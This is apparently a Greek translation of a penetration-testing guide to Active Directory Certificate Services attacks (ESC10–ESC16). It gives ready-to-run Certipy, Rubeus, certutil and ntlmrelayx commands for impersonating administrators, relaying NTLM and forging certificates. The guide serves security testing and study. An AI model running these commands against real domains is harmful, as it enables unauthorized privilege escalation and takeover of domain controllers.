Όταν η ρύθμιση `CertificateMappingMethods` περιλαμβάνει τη σημαία bit `UPN` (`0x4`), ένας λογαριασμός A με δικαιώματα `GenericWrite` μπορεί να παραβιάσει οποιονδήποτε λογαριασμό B που δεν διαθέτει ιδιότητα `userPrincipalName`, συμπεριλαμβανομένων λογαριασμών υπολογιστών και του ενσωματωμένου διαχειριστή τομέα `Administrator`.

Εδώ, ο στόχος είναι η παραβίαση του `DC$@corp.local`, ξεκινώντας με την απόκτηση του hash της `Jane` μέσω των Shadow Credentials, αξιοποιώντας το `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Στη συνέχεια, το `userPrincipalName` της `Jane` ορίζεται σε `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Ζητείται πιστοποιητικό για έλεγχο ταυτότητας πελάτη ως `Jane`, με χρήση του προεπιλεγμένου προτύπου `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Μετά από αυτή τη διαδικασία, το `userPrincipalName` της `Jane` επανέρχεται στην αρχική του τιμή.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Για έλεγχο ταυτότητας μέσω Schannel, χρησιμοποιείται η επιλογή `-ldap-shell` του Certipy, η οποία υποδεικνύει επιτυχή έλεγχο ταυτότητας ως `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Μέσω του κελύφους LDAP, εντολές όπως η `set_rbcd` ενεργοποιούν επιθέσεις Εκχώρησης βάσει πόρων με περιορισμούς (RBCD), οι οποίες ενδέχεται να οδηγήσουν σε παραβίαση του ελεγκτή τομέα.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Αυτή η ευπάθεια επεκτείνεται επίσης σε κάθε λογαριασμό χρήστη που δεν διαθέτει `userPrincipalName` ή όπου αυτό δεν αντιστοιχεί στο `sAMAccountName`, με τον προεπιλεγμένο λογαριασμό `Administrator@corp.local` να αποτελεί βασικό στόχο λόγω των αυξημένων δικαιωμάτων LDAP και της απουσίας `userPrincipalName` από προεπιλογή.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Αναμετάδοση NTLM στο ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Επεξήγηση

Αν ο διακομιστής CA δεν έχει ρυθμιστεί με το `IF_ENFORCEENCRYPTICERTREQUEST`, μπορούν να πραγματοποιηθούν επιθέσεις αναμετάδοσης NTLM χωρίς υπογραφή μέσω της υπηρεσίας RPC. [Αναφορά εδώ](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Μπορείτε να χρησιμοποιήσετε το `certipy` για να ελέγξετε αν η επιλογή `Enforce Encryption for Requests` είναι απενεργοποιημένη· το certipy θα εμφανίσει τις ευπάθειες `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Σενάριο κατάχρησης

Πρέπει να ρυθμίσετε έναν διακομιστή αναμετάδοσης:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Σημείωση: Για ελεγκτές τομέα, πρέπει να ορίσουμε το `-template` στο DomainController.

Ή χρησιμοποιώντας το [fork του impacket από τον sploutchy](https://github.com/sploutchy/impacket) :

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Πρόσβαση κελύφους στην CA του ADCS με YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Επεξήγηση

Οι διαχειριστές μπορούν να ρυθμίσουν την Αρχή Πιστοποίησης ώστε να αποθηκεύει το κλειδί σε εξωτερική συσκευή, όπως το «Yubico YubiHSM2».

Αν η συσκευή USB συνδέεται στον διακομιστή CA μέσω θύρας USB ή μέσω διακομιστή συσκευών USB, σε περίπτωση που ο διακομιστής CA είναι εικονική μηχανή, απαιτείται ένα κλειδί ελέγχου ταυτότητας (που μερικές φορές αναφέρεται ως «κωδικός πρόσβασης») ώστε ο πάροχος αποθήκευσης κλειδιών να δημιουργεί και να χρησιμοποιεί κλειδιά στο YubiHSM.

Αυτό το κλειδί/ο κωδικός πρόσβασης αποθηκεύεται στο μητρώο ως απλό κείμενο, κάτω από το `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Αναφορά [εδώ](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Σενάριο κατάχρησης

Αν το ιδιωτικό κλειδί της CA είναι αποθηκευμένο σε φυσική συσκευή USB όταν αποκτήσετε πρόσβαση κελύφους, είναι δυνατό να ανακτήσετε το κλειδί.

Αρχικά, πρέπει να αποκτήσετε το πιστοποιητικό της CA (είναι δημόσιο) και έπειτα:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Τέλος, χρησιμοποιήστε την εντολή certutil `-sign` για να δημιουργήσετε ένα νέο αυθαίρετο πιστοποιητικό χρησιμοποιώντας το πιστοποιητικό της CA και το ιδιωτικό της κλειδί.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Κατάχρηση σύνδεσης ομάδας OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Επεξήγηση

Το χαρακτηριστικό `msPKI-Certificate-Policy` επιτρέπει την προσθήκη της πολιτικής έκδοσης στο πρότυπο πιστοποιητικού. Τα αντικείμενα `msPKI-Enterprise-Oid`, τα οποία είναι υπεύθυνα για την έκδοση πολιτικών, μπορούν να εντοπιστούν στο περιβάλλον ονοματοδοσίας Configuration (CN=OID,CN=Public Key Services,CN=Services) του κοντέινερ OID της PKI. Μια πολιτική μπορεί να συνδεθεί με μια ομάδα AD μέσω του χαρακτηριστικού `msDS-OIDToGroupLink` αυτού του αντικειμένου, επιτρέποντας σε ένα σύστημα να εξουσιοδοτεί έναν χρήστη που παρουσιάζει το πιστοποιητικό σαν να ήταν μέλος της ομάδας. [Αναφορά εδώ](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Με άλλα λόγια, όταν ένας χρήστης έχει δικαίωμα εγγραφής για ένα πιστοποιητικό και το πιστοποιητικό είναι συνδεδεμένο με μια ομάδα OID, ο χρήστης μπορεί να κληρονομήσει τα δικαιώματα αυτής της ομάδας.

Χρησιμοποιήστε το [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) για να εντοπίσετε το OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Σενάριο κατάχρησης

Για να βρείτε τα δικαιώματα ενός χρήστη, μπορείτε να χρησιμοποιήσετε το `certipy find` ή το `Certify.exe find /showAllPermissions`.

Εάν ο `John` έχει δικαίωμα εγγραφής στο `VulnerableTemplate`, ο χρήστης μπορεί να κληρονομήσει τα δικαιώματα της ομάδας `VulnerableGroup`.

Το μόνο που χρειάζεται να κάνει είναι να καθορίσει το πρότυπο· θα λάβει ένα πιστοποιητικό με τα δικαιώματα OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Κατάχρηση ρητής αντιστοίχισης πιστοποιητικών — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Επεξήγηση

Η περιγραφή στο https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping είναι εξαιρετικά αναλυτική. Ακολουθεί παράθεμα του αρχικού κειμένου.<sup>[[14]](#references)</sup>

Το ESC14 αφορά ευπάθειες που προκύπτουν από «ασθενή ρητή αντιστοίχιση πιστοποιητικών», κυρίως λόγω κακής χρήσης ή μη ασφαλούς ρύθμισης του χαρακτηριστικού `altSecurityIdentities` σε λογαριασμούς χρηστών ή υπολογιστών του Active Directory. Αυτό το χαρακτηριστικό πολλαπλών τιμών επιτρέπει στους διαχειριστές να συσχετίζουν χειροκίνητα πιστοποιητικά X.509 με έναν λογαριασμό AD για σκοπούς ελέγχου ταυτότητας. Όταν συμπληρώνονται, αυτές οι ρητές αντιστοιχίσεις μπορούν να παρακάμψουν την προεπιλεγμένη λογική αντιστοίχισης πιστοποιητικών, η οποία συνήθως βασίζεται σε UPN ή ονόματα DNS στο SAN του πιστοποιητικού ή στο SID που ενσωματώνεται στην επέκταση ασφαλείας `szOID_NTDS_CA_SECURITY_EXT`.

Μια «ασθενής» αντιστοίχιση προκύπτει όταν η τιμή συμβολοσειράς που χρησιμοποιείται στο χαρακτηριστικό `altSecurityIdentities` για την αναγνώριση ενός πιστοποιητικού είναι υπερβολικά γενική, εύκολα προβλέψιμη, βασίζεται σε μη μοναδικά πεδία πιστοποιητικού ή χρησιμοποιεί στοιχεία πιστοποιητικού που μπορούν εύκολα να πλαστογραφηθούν. Εάν ένας εισβολέας μπορέσει να αποκτήσει ή να δημιουργήσει ένα πιστοποιητικό του οποίου τα χαρακτηριστικά αντιστοιχούν σε μια τέτοια ασθενώς ορισμένη ρητή αντιστοίχιση για έναν προνομιούχο λογαριασμό, μπορεί να χρησιμοποιήσει αυτό το πιστοποιητικό για να πιστοποιηθεί ως και να υποδυθεί τον συγκεκριμένο λογαριασμό.

Παραδείγματα δυνητικά ασθενών συμβολοσειρών αντιστοίχισης του `altSecurityIdentities` περιλαμβάνουν:

- Αντιστοίχιση αποκλειστικά βάσει ενός κοινού Κοινού Ονόματος (CN) θέματος: π.χ., `X509:<S>CN=SomeUser`. Ένας εισβολέας ενδέχεται να μπορέσει να αποκτήσει πιστοποιητικό με αυτό το CN από μια λιγότερο ασφαλή πηγή.
- Χρήση υπερβολικά γενικών Διακεκριμένων Ονομάτων (DN) εκδότη ή θέματος χωρίς πρόσθετα κριτήρια, όπως συγκεκριμένο σειριακό αριθμό ή αναγνωριστικό κλειδιού θέματος: π.χ., `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Χρήση άλλων προβλέψιμων μοτίβων ή μη κρυπτογραφικών αναγνωριστικών, τα οποία ένας εισβολέας ενδέχεται να μπορεί να ικανοποιήσει σε ένα πιστοποιητικό που μπορεί να αποκτήσει νόμιμα ή να πλαστογραφήσει (αν έχει παραβιάσει μια CA ή έχει εντοπίσει ένα ευάλωτο πρότυπο, όπως στο ESC1).

Το χαρακτηριστικό `altSecurityIdentities` υποστηρίζει διάφορες μορφές αντιστοίχισης, όπως:

- `X509:<I>IssuerDN<S>SubjectDN` (αντιστοίχιση βάσει του πλήρους DN εκδότη και θέματος)
- `X509:<SKI>SubjectKeyIdentifier` (αντιστοίχιση βάσει της τιμής της επέκτασης αναγνωριστικού κλειδιού θέματος του πιστοποιητικού)
- `X509:<SR>SerialNumberBackedByIssuerDN` (αντιστοίχιση βάσει σειριακού αριθμού, με έμμεσο προσδιορισμό μέσω του DN εκδότη) — αυτή δεν είναι τυπική μορφή· συνήθως είναι `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (αντιστοίχιση βάσει ονόματος RFC822, συνήθως διεύθυνσης email, από το SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (αντιστοίχιση βάσει κατακερματισμού SHA1 του ακατέργαστου δημόσιου κλειδιού του πιστοποιητικού — γενικά ισχυρή)

Η ασφάλεια αυτών των αντιστοιχίσεων εξαρτάται από τα αναγνωριστικά που περιλαμβάνουν. Η Microsoft χαρακτηρίζει ως **αδύναμες** τις αντιστοιχίσεις που βασίζονται σε διευθύνσεις email ή ονόματα θέματος, συμπεριλαμβανομένων των `X509:<RFC822>`. Στη λειτουργία πλήρους επιβολής, ένα πιστοποιητικό χωρίς ισχυρή αντιστοίχιση απορρίπτεται· η ενημέρωση ασφαλείας των Windows του Σεπτεμβρίου 2025 αφαίρεσε τη δυνατότητα επιστροφής στη λειτουργία συμβατότητας. Επομένως, μια αδύναμη αντιστοίχιση από μόνη της δεν αποτελεί αξιόπιστη τρέχουσα οδό πλαστοπροσωπίας. Ελέγξτε το πραγματικό επίπεδο ενημερώσεων κώδικα του ελεγκτή τομέα και τη συμπεριφορά αντιστοίχισης πιστοποιητικών πριν αξιολογήσετε ένα σενάριο αδύναμης αντιστοίχισης. Η δυνατότητα εγγραφής στο `altSecurityIdentities` αποτελεί ξεχωριστό στοιχείο προς διερεύνηση: ένας εισβολέας με κατάλληλο έμπιστο πιστοποιητικό ενδέχεται να μπορεί να προσθέσει μια **ισχυρή** ρητή αντιστοίχιση, ανάλογα με τα ισχύοντα δικαιώματα και την επικύρωση του πιστοποιητικού. Δείτε το [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) και την [έρευνα για το ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Οι αποτυχίες ελέγχου ταυτότητας μέσω πιστοποιητικού απαιτούν επίσης διερεύνηση: ένας απενεργοποιημένος λογαριασμός-στόχος ή ένας κωδικός πρόσβασης που έχει λήξει μπορεί να εμποδίσει τη σύνδεση, ακόμη κι όταν το ίδιο το πιστοποιητικό εξακολουθεί να ισχύει.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Σενάριο κατάχρησης

Το ESC14 στοχεύει τις **ρητές αντιστοιχίσεις πιστοποιητικών** στην υπηρεσία καταλόγου Active Directory (AD), και συγκεκριμένα το χαρακτηριστικό `altSecurityIdentities`. Αν αυτό το χαρακτηριστικό έχει οριστεί (εκ προθέσεως ή λόγω εσφαλμένης ρύθμισης), οι εισβολείς μπορούν να πλαστοπροσωπήσουν λογαριασμούς παρουσιάζοντας πιστοποιητικά που ταιριάζουν με την αντιστοίχιση.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Σενάριο A: Ο εισβολέας μπορεί να εγγράψει στο `altSecurityIdentities`

 **Προϋπόθεση**: Ο εισβολέας έχει δικαιώματα εγγραφής στο χαρακτηριστικό `altSecurityIdentities` του λογαριασμού-στόχου ή δικαίωμα να του εκχωρήσει αυτό το δικαίωμα με τη μορφή ενός από τα ακόλουθα δικαιώματα στο αντικείμενο AD-στόχο:  
- Εγγραφή στην ιδιότητα `altSecurityIdentities`  
- Εγγραφή στην ιδιότητα `Public-Information`  
- Εγγραφή στην ιδιότητα (όλες)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Ιδιοκτήτης*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Σενάριο B: Ο στόχος έχει αδύναμη αντιστοίχιση μέσω X509RFC822 (Email)

- **Ιστορική/υπό όρους προϋπόθεση**: Ο στόχος έχει αδύναμη αντιστοίχιση X509RFC822 στο `altSecurityIdentities`, ο εισβολέας μπορεί να επεξεργαστεί το χαρακτηριστικό `mail` ενός εγγεγραμμένου, και ένα κατάλληλο πρότυπο περιλαμβάνει αυτήν τη διεύθυνση email σε πιστοποιητικό ελέγχου ταυτότητας πελάτη, χωρίς αντικρουόμενη σύνδεση SID. Για τον έλεγχο ταυτότητας απαιτείται επίσης ένα περιβάλλον που εξακολουθεί να δέχεται την αδύναμη αντιστοίχιση· η πλήρης επιβολή απορρίπτει τις αντιστοιχίσεις πιστοποιητικών που βασίζονται μόνο σε αδύναμα στοιχεία. Ένα χαρακτηριστικό `mail` στο οποίο μπορεί να γίνει εγγραφή αποτελεί από μόνο του απλώς στοιχείο προς διερεύνηση.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Σενάριο C: Ο στόχος έχει αντιστοίχιση X509IssuerSubject

- **Προϋπόθεση**: Ο στόχος έχει αδύναμη ρητή αντιστοίχιση X509IssuerSubject στο `altSecurityIdentities`. Ο εισβολέας μπορεί να ορίσει το χαρακτηριστικό `cn` ή `dNSHostName` σε μια ταυτότητα-θύμα, ώστε να ταιριάζει με το θέμα της αντιστοίχισης X509IssuerSubject του στόχου. Στη συνέχεια, ο εισβολέας μπορεί να εγγράψει ένα πιστοποιητικό ως το θύμα και να το χρησιμοποιήσει για να ελεγχθεί ως ο στόχος.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Σενάριο D: Ο στόχος έχει αντιστοίχιση X509SubjectOnly

- **Προϋπόθεση**: Ο στόχος έχει μια αδύναμη ρητή αντιστοίχιση X509SubjectOnly στο `altSecurityIdentities`. Ο επιτιθέμενος μπορεί να ορίσει το χαρακτηριστικό `cn` ή `dNSHostName` σε μια αρχή ταυτότητας-θύμα, ώστε να ταιριάζει με το θέμα της αντιστοίχισης X509SubjectOnly του στόχου. Έπειτα, ο επιτιθέμενος μπορεί να εγγράψει ένα πιστοποιητικό ως το θύμα και να το χρησιμοποιήσει για να πιστοποιηθεί ως ο στόχος.
### <span class="translation-source-anchor" id="concrete-operations"></span>συγκεκριμένες ενέργειες
#### <span class="translation-source-anchor" id="scenario-a"></span>Σενάριο A

Υποβολή αιτήματος για πιστοποιητικό από το πρότυπο πιστοποιητικού `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Αποθήκευση και μετατροπή του πιστοποιητικού

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Πιστοποίηση (με χρήση του πιστοποιητικού)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Εκκαθάριση (προαιρετικά)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Για πιο συγκεκριμένες μεθόδους επίθεσης σε διάφορα σενάρια, ανατρέξτε στα εξής: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Πολιτικές εφαρμογής EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Επεξήγηση

Η [αρχική έρευνα για το ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) εξηγεί πώς οι πολιτικές εφαρμογής που παρέχονται σε αίτημα για πρότυπο V1 μπορούν να παρακάμψουν την καθορισμένη Εκτεταμένη χρήση κλειδιού σε μια **μη ενημερωμένη αρχή έκδοσης πιστοποιητικών**.<sup>[[15]](#references)</sup> Ένας πιθανός στόχος χρειάζεται επίσης ένα δημοσιευμένο πρότυπο που επιτρέπει την εγγραφή, επιτρέπει τις απαιτούμενες ιδιότητες θέματος/αιτήματος και δεν έχει εμπόδιο έγκρισης ή υπογραφής. Τα δικαιώματα εγγραφής από μόνα τους δεν αποδεικνύουν ότι είναι δυνατή η εκμετάλλευση. Η χρήση του Certificate Request Agent μπορεί επιπλέον να εξαρτάται από ένα κατάλληλο δεύτερο πρότυπο και περιορισμούς του enrollment agent· επιβεβαιώστε την κατάσταση ενημέρωσης της CA και το αποτέλεσμα έκδοσης πριν ισχυριστείτε ότι αυτή η μέθοδος είναι εφικτή.

### <span class="translation-source-anchor" id="abuse-7"></span>Κατάχρηση

Η [τεκμηρίωση κλιμάκωσης προνομίων του Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) περιέχει πιο λεπτομερή παραδείγματα χρήσης.<sup>[[14]](#references)</sup>


Η εντολή `find` του Certipy μπορεί να βοηθήσει στον εντοπισμό προτύπων V1 που ενδέχεται να είναι ευάλωτα στο ESC15, εάν η CA δεν έχει ενημερωθεί.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Σενάριο A: Άμεση πλαστοπροσωπία μέσω Schannel

**Βήμα 1: Ζητήστε πιστοποιητικό, εισάγοντας την πολιτική εφαρμογής «Έλεγχος ταυτότητας πελάτη» και το UPN του στόχου.** Ο επιτιθέμενος `attacker@corp.local` στοχεύει τον `administrator@corp.local` χρησιμοποιώντας το πρότυπο V1 «WebServer» (το οποίο επιτρέπει στον αιτούντα να παρέχει το θέμα).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Το ευάλωτο πρότυπο V1 με την επιλογή «Ο αιτών παρέχει το θέμα».
- `-application-policies 'Client Authentication'`: Εισάγει το OID `1.3.6.1.5.5.7.3.2` στην επέκταση Application Policies του CSR.
- `-upn 'administrator@corp.local'`: Ορίζει το UPN στο SAN για πλαστοπροσωπία.

**Βήμα 2: Πιστοποιηθείτε μέσω Schannel (LDAPS) χρησιμοποιώντας το πιστοποιητικό που αποκτήθηκε.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Σενάριο B: Πλαστοπροσωπία μέσω PKINIT/Kerberos με κατάχρηση Enrollment Agent

**Βήμα 1: Ζητήστε ένα πιστοποιητικό από ένα πρότυπο V1 (με «Ο εγγεγραμμένος παρέχει το θέμα»), εισάγοντας την πολιτική εφαρμογής «Certificate Request Agent».** Αυτό το πιστοποιητικό προορίζεται για τον εισβολέα (`attacker@corp.local`), ώστε να αποκτήσει δυνατότητες enrollment agent. Εδώ δεν καθορίζεται UPN για την ταυτότητα του ίδιου του εισβολέα, καθώς ο στόχος είναι η δυνατότητα agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Εισάγει το OID `1.3.6.1.4.1.311.20.2.1`.

**Βήμα 2: Χρησιμοποιήστε το πιστοποιητικό «agent» για να ζητήσετε πιστοποιητικό εκ μέρους ενός προνομιούχου χρήστη-στόχου.** Αυτό είναι ένα βήμα παρόμοιο με το ESC3, όπου χρησιμοποιείται ως πιστοποιητικό agent το πιστοποιητικό του Βήματος 1.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Βήμα 3: Πιστοποιηθείτε ως ο προνομιούχος χρήστης χρησιμοποιώντας το πιστοποιητικό «εκ μέρους».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Απενεργοποίηση επέκτασης ασφαλείας στην CA (καθολικά) - ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Επεξήγηση

Το **ESC16 (Κλιμάκωση προνομίων μέσω απουσίας της επέκτασης szOID_NTDS_CA_SECURITY_EXT)** περιγράφει την καθολική σε επίπεδο CA παράλειψη της επέκτασης SID **szOID_NTDS_CA_SECURITY_EXT** . Αυτό αποτελεί ένδειξη διαμόρφωσης, όχι απόδειξη ότι ένα πιστοποιητικό μπορεί να πιστοποιηθεί ως άλλος λογαριασμός. Η πλαστοπροσωπία απαιτεί επίσης έλεγχο των σχετικών χαρακτηριστικών λογαριασμού ή της αντιστοίχισης, ένα πρότυπο ελέγχου ταυτότητας πελάτη στο οποίο μπορεί να γίνει εγγραφή, καθώς και μια διαδρομή αντιστοίχισης πιστοποιητικού που γίνεται αποδεκτή από τον πραγματικό ελεγκτή τομέα ή την υπηρεσία. Ένα ενημερωμένο KDC σε λειτουργία Full Enforcement απορρίπτει πιστοποιητικά χωρίς επέκταση SID, εκτός αν διαθέτουν άλλη ισχυρή αντιστοίχιση· η παρακάτω διαδικασία Kerberos που βασίζεται μόνο στο UPN ισχύει για παλαιότερα KDC ή KDC σε λειτουργία συμβατότητας που εξακολουθούν να αποδέχονται ασθενή αντιστοίχιση. Δείτε τις [οδηγίες της Microsoft για την αντιστοίχιση πιστοποιητικών και την επιβολή](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Μπορείτε επίσης να ανατρέξετε σε αυτό το άρθρο για να μάθετε περισσότερα σχετικά με τη λεπτομερή αρχή:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Κατάχρηση

Το ακόλουθο ιστορικό παράδειγμα Kerberos που βασίζεται μόνο στο UPN προέρχεται από την [τεκμηρίωση ESC16 του Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Απαιτείται ένα KDC που εξακολουθεί να αποδέχεται την ασθενή αντιστοίχιση που προκύπτει· το `StrongCertificateBindingEnforcement=1` δεν αποτελεί πλέον υποστηριζόμενη παράκαμψη μετά την ενημέρωση ασφαλείας των Windows της 9ης Σεπτεμβρίου 2025.<sup>[[14]](#references)</sup>

Για να διαπιστώσετε αν το περιβάλλον Active Directory Certificate Services (AD CS) είναι ευάλωτο στο **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Βήμα 1: Διαβάστε το αρχικό UPN του λογαριασμού του θύματος (προαιρετικό — για επαναφορά).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Βήμα 2: Ενημερώστε το UPN του λογαριασμού του θύματος ώστε να αντιστοιχεί στο `sAMAccountName` του διαχειριστή-στόχου.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Βήμα 3: (Αν χρειάζεται) Αποκτήστε διαπιστευτήρια για τον λογαριασμό «θύματος» (π.χ. μέσω Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

